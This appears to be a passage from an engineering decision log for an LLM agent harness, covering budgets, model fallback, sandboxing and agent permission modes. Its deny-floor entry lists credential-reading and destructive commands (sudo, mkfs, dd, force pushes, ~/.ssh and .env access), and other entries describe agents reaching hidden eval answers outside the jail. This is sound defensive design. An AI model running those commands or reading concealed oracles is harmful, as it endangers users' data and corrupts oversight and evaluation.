| A39 | Q51: where the 3 h / 1 h defaults live | **In the loader (`DEFAULT_TIME_LIMITS` in `src/config/index.ts`), for `[budget]` and `[budget_agentic]`;** the core's `defaultBudget()` keeps everything off (0), so that whoever builds a `Budget` by hand (tests, `hx mcp` by injection) does not inherit a clock. The watchdog belongs to the **run** (`run`/`resume`/`runWorkflow`/`runAgentic`), not to the agent; it stays **out** of the interactive session (`openSession`, waiting for the operator is idle by nature) and of the legacy path (`runLegacy`) | `src/config/index.ts`; `armIdle` in `src/orchestrator/machine.ts` |
| A40 | Q52: where the children's budget comes from in `--agentic` and what the fair slice is | **From `[budget_agentic]`, with the usual slice rule.** Before, only the manager used `[budget_agentic]`; `delegate`/`spawn_team` took the slice from the normal `[budget]` (`max_llm_calls = 80` in the observatório: children stopped at "gasto=70 teto=70" and "gasto=80 teto=80", run `20261005T170638-8b305b`). Now `runAgentic` swaps `Orchestrator.budget` for `[budget_agentic]` and rebuilds the registry: manager, children and their `<run_context>` read the same ceiling. The slice stays that of `childBudgetFrom`: 30% of the ceiling (`delegate`) or 30%/n (`spawn_team`, with n = assignments of the call; until 2026-10-08 the code divided by the number of delegable profiles, which with 16 profiles gave ~2% to each worker; `test/tools/team.test.ts` "BUDGET") added to the run's spend and capped at the ceiling — "what remains" comes in as a limit, not as a base; ceiling 0 stays unlimited in the child. **Discarded:** 30% of what remains (shrinks in geometric progression and kills re-delegation, which the real run did 4 times). The interactive session (`openSession`) does not change: residual risk | `runAgentic` in `src/orchestrator/machine.ts`; `test/orchestrator/agentic-honesto.test.ts` "AG.1" |
| A41 | Q52: git identity in `commit` inside the jail | **Resolved on the host and passed in the command's environment.** In the orchestrator mode ai-jail neither inherits the environment (`--inherit-env` comes off) nor sees `~/.gitconfig`; measured: `git commit` in the jail exits with "unable to auto-detect email address (got '…@ai-sandbox.(none)')". Order: `git -C <raiz> config user.name/user.email` on the host (local + global) → config's `[git] user_name/user_email` → `hx <hx@localhost>`. It goes as a `GIT_AUTHOR_*`/`GIT_COMMITTER_*` prefix of `git commit` (not as ai-jail's `--env`): it works the same in jail, local, ssh and container. `commit` is the harness's only git write in the jail (the reviewer's diff uses a temporary index with `git add -N`, without a commit; the snapshot runs on the host) | `resolveGitIdentity`/`gitIdentityEnv` in `src/tools/agentic.ts`; `test/tools/agentic.test.ts` and `test/operations/jail-git.test.ts` "AG.2" |
| A42 | Q52: outcome of `--agentic` when the commit failed or delegated work failed | **`halted_commit_failed` and `halted_delegation_failed`, never `completed`.** The **last** `commit` attempt decides: git failure (`commit_failed`) → class `env`; refusal by the gates (`commit_attempt passed=false`) → `agent`; a later successful commit clears it. A delegation with `ok=false` (`delegate_done`/`child_done`) stays pending until a later delegation **to the same agent** succeeds; the commit does not cover it (in the real run the manager committed only the pure logic after two failures). Class `budget` if some pending one stopped due to `budget_exceeded`/`time_limit`, otherwise `agent`. What was missing goes in `incomplete` in `report.json` and in `agentic_run_end`; the tools' result warns the manager, and the `manager` profile opens the final message with the fact. **Discarded `completed_partial`:** the `completed` prefix closes the ai-memory handoff (A27) and the TUI paints it green. A run without any commit attempt keeps the manager's outcome (residual risk) | `AgenticLedger` in `src/orchestrator/agentic-outcome.ts`; `test/orchestrator/agentic-honesto.test.ts` "AG.3" |
| A43 | Q52 × Q08: `failureClass` of `--agentic` | **Whenever `outcome ≠ completed`.** `finishAgentic` only filled in the class in `halted_resources`/`halted_idle`; now it uses `failureClassOf` like the other exits (A42's explicit class when there is one) | `finishAgentic` in `src/orchestrator/machine.ts` |
| A44 | Q53: how the `run_command` filter treats the backslash | **Like bash.** Outside quotes the backslash makes the next character literal (including `\|`, `;`, `>`, `&` and space); inside double quotes only `\"`, `\\`, `\$` and `` \` `` escape and the backslash disappears — before any other character it stays; inside single quotes nothing escapes. A backslash at the end of the command (line continuation) is refused. Criterion: **the filter sees the same argv that bash executes** (the test compares with the real `bash`). Before, `\"` closed the quotes and the `\|` of a regex became a pipe: 8 read-only `grep`s refused in run `20261005T201818-f5c59e` | `parseCommand` in `src/tools/shell.ts`; `test/tools/shell-quotes.test.ts` |
| A45 | Q54: semantics of the new `llm_call` fields | **`model` stays the served one; `requestedModel` always present; `durationMs` is the wall time of `complete()`.** That is: from sending the 1st attempt to the end of the body, including retries, fallback and the whole streaming, which is what the agent waited for. Latency of the served model alone is left for when there is a use (`model_fallback` already marks the switch). `cachedTokens`/`cacheCreationTokens` only appear when > 0 (a provider that does not report ≠ zero). In Langfuse the new fields go in `metadata`, not in `usageDetails`: hx's `inTokens` already includes the cache (OpenAI convention) and Langfuse's sum would count it twice. The client's `onEvent` sink was not wired in production, so `llm_retry`/`cost_unknown` never reached an `events.jsonl`; now they are wired | `complete` in `src/kernel/llm.ts`; `llm_call` in `src/kernel/loop.ts`; `payloadMeta` in `src/observability/langfuse.ts` |
| A46 | Q54: the `model_not_found` 400 repeated before each 200 and the trios of 401 | **It is hx (and the proxy's refresh failure): a 15-min memory per client.** With the model out of the catalog, each `complete()` asked for the primary model, got the 400 and fell to the fallback; now the unavailable model stays out of the chain for 15 min (the proxy reloads the catalog every 3 h and on a restart; 15 min does not trap the run in a fallback after the model comes back). The skip generates no event: `llm_call` shows `requestedModel ≠ model`. 429 is not memorized (cooldown is per credential and short). **Discarded:** removing the model from the chain until the end of the run (a 3 h run would not see the model come back). **The 401s are the test suite; no production path sends a request without a key.** `test/cli.test.ts` now uses a fake proxy (`Bun.serve`) that answers 401 and counts the hits, and `projeto()` writes its `base_url`. The tests that want "proxy down" stay on `127.0.0.1:9`. **Discarded:** blocking the real proxy in the preload, because the preload does not reach the `hx` subprocesses | `#skipUnavailable` in `src/kernel/llm.ts`; `test/cli.test.ts` |
| A47 | Q54: CLIProxy tool alias (Claude OAuth) | **The 500 `restore Claude OAuth tool name` retries like 502/503/504, and the leaked name gets a hint, without mapping.** It is a proxy failure, not a request failure, and another sample from the model usually passes; once the attempts are exhausted, it goes to the chain. When the alias leaks (`meadow_read_file`, `mcp__economy_require`), the `ERROR: unknown tool` states the real name (`read_file`, if the name ends in `_<ferramenta>`) and the model calls again. **Discarded:** executing through the alias (it would be guessing a tool, possibly a mutating one, from a name invented by the proxy). The proxy is not changed. **2026-10-12: an alias with a single candidate is executed (operator's decision).** In the 26 finance-plan runs, 14 calls refused this way cost one iteration each, all with a single candidate. Candidate = registered tool `t` whose name equals `<palavra>_t`, word in `^[a-z]+$`; the loop resolves the alias before the repetition check, `complete_task`, the hooks and the permission check (which see the real name), emits `tool_alias_resolved {agent, alias, tool}`, the `tool_call` records the real name and the result carries the line ``(called as `<alias>`; ran `<tool>`)``. Without a single candidate, the refusal with the hint remains | `proxyAliasFailure` in `src/kernel/llm.ts`; `resolveAlias`/`aliasCandidates`/`#aliasHint` in `src/tools/registry.ts`; `runToolCalls` in `src/kernel/loop.ts` |
| A48 | Q54 × A42: delegation whose child throws | **Counts as a failed delegation.** `delegate` emits `delegate_done ok=false` with `reason` `llm_error` (LLMError) or `exception` and rethrows: the tool keeps answering `ERROR: running 'delegate' failed` to the manager. In `spawn_team`, the child that throws becomes an `ok=false` result with `ERROR: …` and `child_done`, and the siblings carry on. Before, `Promise.all` rejected without `child_done` and the siblings' work was lost. `AgenticLedger` does not change: it reads the same events | `thrownReason` in `src/tools/subagent.ts`; `runOne` in `src/tools/team.ts` |
| A49 | Q54: vanilla profile model without a chain in a project with its own `[fallback_models]` | **Default chains in the code, under the user's and the project's, and a warning in `hx doctor`.** The vanilla profile (`reviewer` = `gpt-5.6-terra`, `manager` = `claude-opus-5-5`, `reader`/`researcher` = `gpt-oss-120b-medium`) reaches every project through ADR-0018's floor, but its chain only existed in the hx repo's `config.toml`. The quota 429 (`usage_limit_reached`) was already fallbackable since Q07 (tested with the real config): the chain was missing, not the rule. The project's chains win model by model, and `modelo = []` turns a default chain off. The doctor lists role/profile models without any alternative. **Risk:** the default table ages with the profiles; it sits next to the vanilla profiles for when one of them changes model | `DEFAULT_FALLBACK_MODELS`/`modelsWithoutFallback` in `src/config/index.ts`; `hx doctor` in `src/cli.ts` |
| A50 | Q55 × §2 (non-goal "LLM classifier as the only approval barrier"): who decides in `auto` mode | **Supersedes the non-goal for `auto`, by the operator's decision (2026-10-05: "the smartest agents should have the freedom to run the necessary commands or authorize the necessary commands").** The barrier is ai-jail (no network, confined writes) **plus a deterministic floor** that no one authorizes; within them, the agent decides. There is no LLM classifier: floor and classes are code. **Discarded:** the first design of this track (pause and wait for the operator's `hx approve` per file, with a timeout) — the operator does not want to approve anything | [ADR-0024](../adr/ADR-0024-modo-de-permissao-auto-agentes-decidem-dentro-do-jail-e-de-um-piso-deterministico.md); `src/permissions/policy.ts` |
| A51 | Q55: `auto` outside the jail | **Works, with a warning.** In `local`/`ssh`/`container` the barrier is only the floor: the report records `auto_without_jail` and `hx doctor` warns. **Discarded:** requiring the jail (the operator runs in a VM and over ssh) | `Orchestrator` in `src/orchestrator/machine.ts`; `test/orchestrator/permissions-auto.test.ts` "Q55.3" |
| A52 | Q55: how the child gets permission for destructive actions in `--agentic` | **The manager's `authorize(agent, pattern, reason)` tool**, deterministic and auditable: the child receives `BLOCKED: needs authorization from the manager: <motivo>` and reports; the manager authorizes and delegates again; the authorization holds until the end of the run for that profile (or `*`). `pattern` = exact tokens of each destructive part (a trailing `*` frees the rest) or `path:<glob>` for a protected path; a pattern that falls into the floor is refused. **Discarded:** a synchronous call to the manager's model to judge (non-deterministic, expensive, injectable through the request); token prefix like the allowlist (`rm -rf build` would cover `rm -rf build src`) | `AutoPolicy.authorize`/`authorizeTool` in `src/permissions/auto.ts`; `test/permissions/policy.test.ts`; `test/orchestrator/permissions-auto.test.ts` "Q55.5" |
| A53 | Q55: who has authority | **Field `authority: true` in the profile's frontmatter; today only `manager`.** It runs destructive actions directly and, only in `auto`, receives `authorize` injected by the orchestrator (`toolsOf`), outside `tools:` because it only exists in that mode. The floor applies to it too | `AgentProfile.authority` in `src/subagents/profiles.ts`; `.ai/agents/manager.md` |
| A54 | Q55: the floor and the classes | **Floor:** writing/removal outside the root (a non-read-only command with an outside path; `write_file`/`edit_file` outside), `.env*`/`*credentials*`/`~/.ssh`/CLIProxy config (read or write, any tool), `sudo`/`doas`/`su`/`runuser`/`pkexec`, disk/system (`mkfs*`, `dd of=`, `fdisk`, `parted`, `wipefs`, `shutdown`, `reboot`, `poweroff`, `halt`, `systemctl reboot\|poweroff\|halt`), `git push --force`/`-f`/`+refspec` or to `main`/`master`; through wrappers and `bash -c`; an unreadable command scanned piece by piece. **Destructive:** Q32 + `git push`, `git reset --hard`, `git clean` (except `-n`), mass `git checkout`/`restore` (`.`, `:/`, directory, glob or more than 3 paths; `checkout -f`), `chmod/chown/chgrp -R`, protected write, unreadable command and a hook's `ask`. The strict hook does not gain the new families (strict does not change) | `floorReason`/`classifyCall` in `src/permissions/policy.ts`; `test/permissions/policy.test.ts` |
| A55 | Q55: without a manager — workflow and workers | **The destructive action of an agent without authority stays BLOCKED** with the explanation (there is no one to authorize); the benign one runs. Workers (ADR-0016) use the same policy without a manager, with their jail's path capability intact; the `permitted` mark in the `ToolContext` (only the loop sets it) is what exempts `run_command` from the allowlist | `runnerFor(…, { worker: true })` and `AutoPolicy.withAllowlist`; `test/orchestrator/permissions-auto.test.ts` "Q55.3/Q55.5" |
| A56 | Q55: auditing and text for the model | **Events `auto_command` (every command outside the allowlist that runs, with `classification` and `authorizedBy` = `auto`/`authority`/`manager:g<n>`), `auto_blocked` (every refusal, with `floor`) and `authorization_granted`; authorizations also in `.ai/runs/<runId>/authorizations.jsonl` and in `hx authorizations [--run] [--json]` (read-only).** In `<run_context>`, only in `auto`, the line `permissions: auto — …` per role (authority, child with a manager, without a manager); in `strict`, the allowlist's BLOCKED says how the operator allows it instead of "Ask the human to authorize it." The hook gate stays synchronous (nothing waits for a human); `checkToolCall` gains `collectAsk` so that an `ask` does not hide a later hard denial. Q51 untouched | `src/permissions/auto.ts`, `src/cli-commands/authorizations.ts`, `src/prompts/run-context.ts`, `STRICT_HINT` in `src/tools/shell.ts`, `src/hooks/registry.ts` |
| A57 | Q56 × SPEC-0011 F37: where the MCP jail lives | **Outside the server; inside each run.** The server only launches and reads runs; what executes tools is the run, through the project's backend (`jail` by default, failing closed — Q31). With the server in the jail, the detached run inherited a jail without network/key and nested inside its own, the project's registration dropped (`CONNECTION_CLOSED`) and `ai-jail` rewrote the repo's `.ai-jail`. F37 is superseded by this one | `.mcp.json`; `test/cli.test.ts` "Q56.7"; ADR-0025 |
| A58 | Q56: who chooses the runId | **Whoever launches.** `hx_start` generates the id (same format as the Orchestrator) and passes `--run-id`; that way it returns the id immediately, without waiting or guessing from the newest folder (a race with parallel runs). `assertRunId` validates it before any effect | `Orchestrator` (`opts.runId`), `src/cli.ts` (`--run-id`); `test/orchestrator/run-id.test.ts`, `test/cli.test.ts` "Q56.1" |
| A59 | Q56: how the run is detached and where pid and log live | **`setsid` + `unref`, stdio to a file, everything inside the run's folder.** `process.json` (pid, start, mode) and `process.log` live in `.ai/runs/<id>/` — nothing new outside the project's runs folder (which the projects' git already ignores). `hx_start` waits up to 3 s for the first event; if the process exits earlier (Q48 admission refused, invalid config), it returns the reason with the end of the log and deletes the folder, with no ghost run. Interrupting checks in `/proc/<pid>/cmdline` that the pid still belongs to the run | `src/mcp/control.ts`; `test/mcp/control.test.ts` |
| A60 | Q56: the synchronous `hx__<workflow>` | **They stay, with a warning.** The description gains "Synchronous: blocks until the workflow ends. Prefer hx_start for long work." Removing them would break whoever already uses them; the new path covers the same use without tying up the session | `src/mcp/server.ts`; `test/mcp/server.test.ts` |
| A61 | Q57 × Q01 (D2): IMPLEMENT that stops at the limit after writing | **The gates decide on what exists.** Only `max_iterations` and `exploration_limit` of the IMPLEMENT phase, and only when the working tree diff (with new files, without hx's runs folder) changed relative to the one before the phase: emits `implement_limit_salvaged {reason}` and continues to VALIDATE (green → REVIEW, red → CORRECT as usual). Without a new diff or with git failing, `halted_no_progress` as in Q01. `repetition_limit`/`truncated` and CORRECT stay out: a repeated loop is not progress, and CORRECT already has the corrections budget. `runLegacy` does not change | `src/workflows/implement.ts` (`SALVAGEABLE`); `test/workflows/runner.test.ts` "Q57.1"; `test/orchestrator/e2e-fake-llm.test.ts` "Q57.1" |
| A62 | Q57 × Q04: environment assignment before the command in strict | **Closed list, simple value.** `FORCE_COLOR`, `NO_COLOR`, `CI` and `TERM` with a value `[A-Za-z0-9_.-]{0,32}` may prefix a part; the allowlist prefix matches on the tokens after them. Any other variable (`PATH=`, `LD_PRELOAD=`, `NODE_OPTIONS=`…) changes what runs and stays blocked; an assignment alone is an empty part. They are output/terminal-only variables: they do not open a new program | `ENV_PREFIX` in `src/tools/shell.ts`; `test/tools/shell.test.ts` "Q57.2" |
| A63 | Q57: scratch files that reach the commit | **The reviewer decides; the code only warns.** The reviewer receives the `New untracked files` section and the profile says to reject a new file the task does not ask for; VALIDATE emits `stray_file_suspect {path}` (once per file) for a scratch name (`scratch*`, `tmp*`, `temp*`, `debug*` followed by `.`/`_`/`-` or end, folder `tmp/`/`temp/`, `*.log`, `*.tmp`). The warning does not fail: the name is a heuristic, and a `debug.ts` may be what was asked for | `newFilesBlock`/`isStrayFile` in `src/prompts/review.ts`, `untrackedFiles` in `src/orchestrator/handoff.ts`; `test/prompts/review.test.ts` and `test/workflows/runner.test.ts` "Q57.3" |
| A64 | Q57 × ADR-0007 amendment: when to warn about exploration | **`exploration_nudge_after` 12 → 8; `exploration_stop_after` stays 20.** With 12, the warning arrived with 8 reads of slack and the model had already decided to explore; with 8, 12 reads remain to change course. The profile asks for the first edit after reading only what the task points to. The hard limit does not change: A61's salvage covers whoever stops at it after writing | `DEFAULT_COMPACTION` in `src/kernel/compaction.ts`; `test/kernel/loop.test.ts`, `test/config.test.ts` |
| A67 | Q58: 400 `stream_options can only be set if stream is true` | **Retries the same model without streaming, once, and remembers it for the next calls; if it still fails, goes to the fallback chain.** hx only sends `stream_options` together with `stream: true` (a valid request); what is wrong is the provider path in the proxy, which converts the request to non-streaming and forgets the field (seen with `gpt-oss-120b-medium`, run `20261006T003651-79e48c`: the delegation to the researcher died with a 400 without falling to Haiku). The model works — only streaming does not —, so switching models right away would waste the preferred one; and a generic 400 stays fatal (A46). Whoever asked for a stream receives the whole response in a single chunk; event `llm_stream_disabled` | `streamUnsupported` and `#noStream` in `src/kernel/llm.ts`; `test/kernel/llm.test.ts` (two cases) |
| A70 | Q59: `hx eval` with the real agent after Q48 | **Explicit `env` in the `Bun.spawn` of `hx run`.** `hx eval` is governed (Q48): it takes the machine lock and writes `HX_RUN_TOKEN` into `process.env`; `Bun.spawn` without `env` does not pass on mutations of `process.env` (measured on Bun 1.4.2: `process.env.X = "y"` and a child `sh -c 'echo $X'` prints empty). Each child `hx run` tried the lock, was refused in 0.1 s ("já há um run pesado nesta máquina … hx eval") and the attempt exited `error/env` with 0 tokens: since Q48 the eval with the real agent had not been running. Inside `bun test` the mutation passes, which hid the defect; the test runs in a separate process. An attempt without a summary now keeps the end of stderr (`hx-stderr.txt`) | `src/eval/agent.ts` (`hxAgent`); `test/eval/runner.test.ts` "Q59/A70" |
| A71 | Q59: room 08 that violated M2 (§8.1) | **Nothing in the smoke suite; M2 measured per attempt.** Operator's decision of 2026-10-05: os-study-planner no longer tests hx; the smoke suite (01–08) and the baselines `f05ae73`/`df34c2d` stay frozen as history, neither run nor fixed. Each attempt records `reviewApproved` (the `approved` of the last `review` event; `null` without a review) and `falseApproval` (reviewer APPROVED and oracle failed); the summary counts `falseApprovals` per case and in total and `hx eval` prints `⚠ M2`. Before discarding the room, the run, the diff against the base and the oracle's output go to `evals/results/<ts>/<runId>/`, to read what the reviewer saw | `src/eval/{agent,runner,summary}.ts`; `test/eval/runner.test.ts` "Q59/M2", "Q59: a tentativa deixa o run"; `test/eval/summary.test.ts` "Q59/M2" |
| A72 | Q59: how a real case is packaged | **Initial tree copied, not a reference to a checkout.** `evals/observatorio/<caso>/repo/` is the tree of the parent of the task's commit (without `tui/`, without hx's `config.toml`, without research, only the case's task in docs/tarefas); the room becomes a new repo with that tree in the root commit (`git add -f`: the real fixtures live under .ai/runs), the suite's overlay in the second commit and `bun install --frozen-lockfile` from the case's `bun.lock`. `reference/` (the files of the task's commit) sits next to the oracle, with the same exposure as the hidden tests: the room only receives `repo/` and the jail does not mount `evals/`. `origin` records both commits. hx's `bun test` now scans only `test/` (`bunfig.toml`), because the packaged repos have their own `*.test.ts` | `src/eval/{suite,workspace}.ts`; `evals/.gitignore`; `test/eval/observatorio.test.ts` "sala empacotada" |
| A73 | Q59: a fair oracle (the M2 lesson) | **Hidden tests only through the task's contract.** The tests of the task's commit were rewritten to what the task fixes: no internal name it does not give (`readTimeline`, `startServer`, `readEventPayload`, `FileReader`) and nothing it does not ask for (ISO `ts` in the payload event, the `warnings` of a malformed `loadConfig`, the `ok=` format of the detail). Criterion 4 of F3d-3 (index by offset) can only be seen from the inside and stays with the agent's tests. Editing an existing test is allowed (the F3d-3 reference adjusts types in `server.test.ts`/`web.test.ts`); removing or disabling one is not. `--check-oracles` proves failure at the start **and** pass on the reference | `evals/observatorio/*/oracle/`, `evals/observatorio/lib.sh` (`tests_not_weakened` by name); `test/eval/observatorio.test.ts` "oráculos" |
| A74 | Q59: which observatório tasks become cases | **F1b, F2 and the API part of F3d-3.** Left out: F1 (the fixtures were invented; the real ones arrived in F1b), F5d (the contract only exists through injectable interfaces without fixed names; the oracle would have to guess the shape) and the Go TUI of F3d-3 (another runtime, `tui:*` gates). The F3d-3 payload fixture is the real conversation of an hx run in the observatório: it goes in as a test fixture (scanned for secret patterns, nothing found); no .ai/runs folder from the runs that delivered the tasks goes along. Tasks copied as they were, except F3d-3, trimmed to the API and item 4 | `evals/observatorio/*/task.md`, `origin` |
| A75 | Q60: 429 `usage_limit_reached` repeated on every call | **Exhausted quota enters A46's 15-min memory; the ordinary 429 stays without memory.** A46 left the 429 out because the proxy's cooldown is per credential and lasts seconds; the account's quota (Codex `usage_limit_reached`, OpenAI `insufficient_quota`) comes back in hours. With the Codex account out of quota (2026-10-05), the reviewer asked for `gpt-5.6-terra`, got the 429 and fell to `claude-sonnet-5` on every call. Detection is by the error text (like `model_not_found`); 15 min, and not the provider's `resets_in_seconds`, because re-authenticating the account in the proxy restores the quota before the deadline. **Discarded:** memorizing every 429 (it would trap the run in the fallback over a cooldown of seconds) | `quotaExhausted` in `src/kernel/llm.ts`; `test/kernel/llm-medicao.test.ts` "Q60" (two cases) |
| A76 | Q61: which tasks go into the expanded suite | **F4, F6 and F5c, API only.** Each one fixes routes and fields in its own task, so the oracle tests through the HTTP route (A73). F4 comes from feature commit `0eb8d36` and parent `b538c18`, not from the merge: the merge's parent (`1bcf21d`) renamed the VM `planner` → `vitrine` without updating two of the observatório's own tests, and the initial tree would be born red. In F6 the two tests come from the reference for the same reason. F6's alerts depend on the clock: the oracle generates the runs in the test with times relative to now, without an injectable clock (a name the task does not fix). In F5c a fake proxy (`Bun.serve`) plays the role of CLIProxy; the journal parser and the windows stay out (no public contract). **Discarded:** F5a (the collector can only be seen through an injectable `ssh`), F5d (A74) and the Go screens | `evals/observatorio/0{4,5,6}-*/`; `test/eval/observatorio.test.ts` |
| A77 | Q61: the `gate_tests` gate did not see a red test | **`bun test` exit captured directly.** `${PIPESTATUS[0]}` after `out="$(bun test … | _strip)"` is always 0 (the pipe runs in the substitution's subshell); the gate only failed by the minimum count of green tests. Found while packaging case 04: two red tests of the tree passed. Baseline `50b2f1b` was measured with the blind gate; the new baseline replaces it | `evals/observatorio/lib.sh`; `test/eval/observatorio.test.ts` "Q61: teste vermelho…" |
| A78 | Q61: reviewer that spends its iterations reading | **Last turn without tools asking for the verdict (`final_verdict: true` in the profile).** In case 03 of the baseline the reviewer used its 12 iterations and exited without a verdict (`completed_unreviewed`). One more call, without tools; the answer goes through `parseVerdict` like any review, and without APPROVED/REJECTED on the 1st line it stays inconclusive. **Discarded:** raising `max_iterations` (the reviewer would spend more reading and the limit would just move) | `finalVerdictTurn` in `src/kernel/loop.ts`; `finalVerdict` in `src/subagents/profiles.ts`; `.ai/agents/reviewer.md`; `test/kernel/loop.test.ts` "Q61" |
| A79 | Q61: hidden solution readable without a jail | **`hx eval` refuses a case with `reference/` in a room whose effective backend is `local`.** `reference/` and `oracle/` live in `evals/`, outside the room, and only the jail (which does not mount `evals/`) prevents reading them by absolute path. The jail already fails closed without ai-jail (Q31), so the hole was only the config declaring `local` | `assertHiddenSafe` in `src/eval/runner.ts`; `test/eval/oracle-failures.test.ts` "Q61" |
| A80 | Q62: the conditioned pending items with real data | **Measure before implementing; no trigger fired.** Sample: 28 real runs with `events.jsonl` (25 from the observatório, `20261004T230224-cde265`…`20261006T011407-757945`, and 3 from estante-livros) and 42 attempts from the three baselines in `evals/baselines/` (`python3 evals/tools/gatilhos-q62/medir.py` and `falhas.py`). Closed with data: Q26 (cascade), Q29, Q33, Q46, L4, L8, L13. Still conditioned with updated evidence: Q36 (G1 0 of 2), Q41 (no run with an active wiki), Q35/L14 (max. 112k tokens per call). **Discarded:** implementing the P2 items just in case — each one has its own risk (edit in the wrong place, a model that does not read the spill, stateful hooks) and the measured gain is below 1–3% | §11; markers **Closed with data (Q62)** and **Revisited (Q62)** on the items |
| A81 | Q35 before trigger L14 | **It was already implemented** (`abe586a`, audited in R6); the operator's decision of 2026-10-07 only closed the guard tests (Q35.1 on full compaction; Q42.4: compaction does not change messages[0..1]). The `history-<n>.jsonl` carries the redacted transcript when the payload is on (default) and only metadata with `HX_LOG_PAYLOADS=0` | `955d108`; `test/kernel/compaction.test.ts`, `test/kernel/compaction-wiki.test.ts` |
| A82 | Q36 before trigger G1 (0 of 2 in Q62) | **Implement by the operator's decision, opt-in.** `hx run --plan` (or `plan: true` in the `implement` workflow, also via MCP) runs the PLAN phase with the `planner` profile (`[models] planner` → the profile's `model:`, `claude-opus-5-5`); writes confined to `.ai/runs/<id>/plan.md` (`src/tools/confine.ts`, the rest returns `BLOCKED:`), plan in the `<plan>` block of IMPLEMENT and CORRECT; without `plan`, identical phases and events. **Discarded:** a config key turning PLAN on for every run (larger surface without data on the gain) | `6e17240`; `test/workflows/runner.test.ts` "Q36.1–2"/"Q36 C3", `test/tools/confine.test.ts`, `test/orchestrator/plan-phase.test.ts` |
| A83 | Q41 before trigger G3 | **Implement by the operator's decision; the measurement comes later.** Stable → volatile order with no behavior cost (the content of the blocks does not change); if Q41.2 does not show the +5 p.p., the order stays and the item closes without a proven gain | `018a960`; `test/wiki/briefing.test.ts`, `test/orchestrator/wiki-integration.test.ts` "Q41.1" |
| A84 | Q46 before trigger G5 | **Implement by the operator's decision; never automatic.** The operator exports and ingests, the curator distills by hand; imported text contained by a fence, `trust: untrusted`, redaction and review | `9137c41`; `test/wiki/command.test.ts` "Q46.1", "C2" |
| A85 | M3 and trigger G2 (LSP) | **A real run of the `spec` workflow wrote SPEC-0017** (`20261007T105559-261b5e`, approved by the reviewer, green gates) — which closes the pending part of M3 —, and SPEC-0017 was implemented by the operator's decision before G2: native read-only `lsp_*` tools with hx's own LSP client (ADR-0029), opt-in in `[[lsp.servers]]`. No default profile lists `lsp_*` (opt-in in the profile too) | `b448f42`, `5999d06`, `5fe2881`; `test/lsp/`, `test/config/lsp-servers.test.ts` |

## 5. Traceability

### 5.1 Júri (H01–H30)

| Origin | Destination | Note |
|---|---|---|
| H01 | Q06 | — |
| H02 | Q07 | — |
| H03 | Q08 | — |
| H04 | Q09 | — |
| H05 | Q11 | D5 arbitrates the oracle |
| H06 | Q13 | — |
| H07 | Q06 (reading of `cached_tokens`) + Q12 | — |
| H08 | Q03 | merged with RC-P0-5 |
| H09 | Q16 | — |
| H10 | Q19 | — |
| H11 | Q17 | A7 |
| H12 | Q05 (group kill) + Q20 | A4: time ceiling already exists |
| H13 | Q18 | — |
| H14 | Q10 | merged with RC-P1-13 |
| H15 | Q29 | conditioned on data |
| H16 | Q26 | cascade conditioned on data |
| H17 | Q24 | A6 |
| H18 | Q25 | — |
| H19 | Q30 | — |
| H20 | Q04 (c1–c2) + Q28 (c3–c4) | — |
| H21 | Q15 | — |
| H22 | Q14 | — |
| H23 | Q31 | merged with RC-P2-18; operator's decision |
| H24 | Q34 | — |
| H25 | Q35 | — |
| H26 | Q36 | A11 |
| H27 | Q37 | — |
| H28 | Q38 | — |
| H29 | Q39 | — |
| H30 | Q32 | A5 |

### 5.2 Revisão cética (18)

| Origin | Destination | Note |
|---|---|---|
| RC-P0-1 non-ok result becomes success | Q01 | — |
| RC-P0-2 allowlist can be bypassed | Q04 | — |
| RC-P0-3 timeout does not kill the group | Q05 | — |
| RC-P0-4 inconclusive review approves | Q02 (a) + Q23 (b, injected diff) | — |
| RC-P0-5 exploration limit can be bypassed | Q03 | — |
| RC-P1-6 zero cost | Q06 | A1, A2 |
| RC-P1-7 `hx eval` | Q11 | — |
| RC-P1-8 per-phase resumption | Q24 | A6 |
| RC-P1-9 503/timeout resilience | Q07 | A3 |
| RC-P1-10 gate feedback loses the tail | Q21 | — |
| RC-P1-11 CORRECT starts from scratch | Q22 | — |
| RC-P1-12 quadratic/unredacted/versioned `events.jsonl` | Q09 (+ warning about a tracked `<projeto>/.ai/runs` in Q10) | "record only the delta" discarded by D4 |
| RC-P1-13 eager skills silently | Q10 | — |
| RC-P2-14 dead `security_monitor` hook | Q32 | — |
| RC-P2-15 symlink | Q27 | — |
| RC-P2-16 `delegate` with wrong budget + dead import | Q15 (event) + Q01 (import in `implement.ts:1`) | — |
| RC-P2-17 parallel reads | Q33 | conditioned on data |
| RC-P2-18 jail for `main` | Q31 | — |

### 5.3 Claims not confirmed in the code (no item)

| Claim | Source | Verification |
|---|---|---|
| "There is no run time ceiling" | H12 | False: `budget.ts:177` (see A4) |
| "`minimatch` is in the core" | H30 | False: only `.ai/hooks/protected_paths.ts:2` (A5) |
| "There is no `[prices]` in hx's config" | RC-P1-6 | False for the hx repo (`config.toml:39`); holds for `init` and the demo (A2) |
| "Workers that ask for network fall back to `local`" | C-M9 (via Júri) | False: they throw an error (`workers/runner.ts:63-67`) |
| "Fallback only on 429" | Júri D9 | Imprecise (A3) |
| "The ai-memory handoff happens at the end of the run" | request Q45 | Imprecise: it is an agent tool, not a phase (A16) |

## 6. Items

Format: problem (evidence) · proposal · files · effort (P hours, M 1–3 days,
G ≥1 week) · risk · priority · criteria. "Run" refers to
`os-study-planner/.ai/runs/<id>` as in the reports.

### Wave 1 — P0: truth, security, cost and failures

#### Q01 · Honest outcome of IMPLEMENT/CORRECT
- **Origin:** RC-P0-1; RC-P2-16 (dead import). **Problem:** `implement.ts:31,88` and `machine.ts:518-522` take `max_iterations`/`interrupted`/`exploration_limit` to VALIDATE; run `20261003T135347-ee80f8` reached `agent_max_iterations` with 0 writes and `phase_done IMPLEMENT ok:true`. `implement.ts:1` imports `childBudget` without using it.
- **Proposal:** D2. `AgentResult` starts carrying `mutated` (it already exists in `AgentLoop.mutated`); `max_iterations`/`exploration_limit` → `halted_no_progress`; `interrupted` → `halted_user`; `completed` without writes ("already satisfied") continues to VALIDATE.
- **Files:** `src/workflows/implement.ts`, `src/orchestrator/machine.ts` (`runLegacy`), `src/kernel/runners.ts` (result type, if needed).
- **Effort** P · **Risk** low (changes an outcome that lies today) · **P0**

| # | Criterion | How to verify |
|---|---|---|
| Q01.1 | An agent that ends in `max_iterations` without writes ends the run with `outcome = halted_no_progress` | `test/workflows/runner.test.ts` "Q01.1": fake LLM with only `read_file` |
| Q01.2 | `exploration_limit` never leads to VALIDATE | same file "Q01.2": event `phase_done IMPLEMENT next=FAIL` |
| Q01.3 | `completed` without writes still reaches VALIDATE | same file "Q01.3" |
